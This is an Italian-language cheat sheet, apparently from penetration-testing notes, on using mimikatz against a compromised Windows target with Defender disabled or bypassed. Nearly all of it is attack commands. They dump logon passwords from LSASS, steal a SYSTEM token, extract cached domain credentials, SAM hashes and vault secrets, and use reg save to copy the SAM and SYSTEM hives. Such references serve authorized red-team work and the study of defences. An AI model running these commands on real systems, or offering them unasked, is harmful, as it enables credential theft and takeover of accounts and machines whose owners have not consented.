# mimikatz — Estrazione credenziali Windows

⚠️ **Tool Windows-only**: gira sul target compromesso (delivery via upload), richiede **Administrator** e Defender disabilitato/aggirato. Estrae credenziali da LSASS, SAM, LSA cache, vault.

## Uso (sul target, cmd/PowerShell da Administrator)

```
mimikatz # privilege::debug          :: abilita SeDebugPrivilege (richiesto)
mimikatz # sekurlsa::logonpasswords  :: credenziali sessioni attive da LSASS
mimikatz # token::elevate            :: ruba token SYSTEM
mimikatz # lsadump::cache            :: credenziali dominio cached (MsCacheV2)
mimikatz # lsadump::sam /sam:SAM /system:SYSTEM  :: hash locali da hive copiati
mimikatz # vault::list               :: lista credenziali nel vault
mimikatz # vault::cred /export       :: esporta credenziali vault
```

## Copia degli hive SAM/SYSTEM (prerequisito)

```powershell
reg save HKLM\SAM C:\Users\Administrator\Desktop\SAM
reg save HKLM\SYSTEM C:\Users\Administrator\Desktop\SYSTEM
```

> Fonte: https://github.com/gentilkiwi/mimikatz
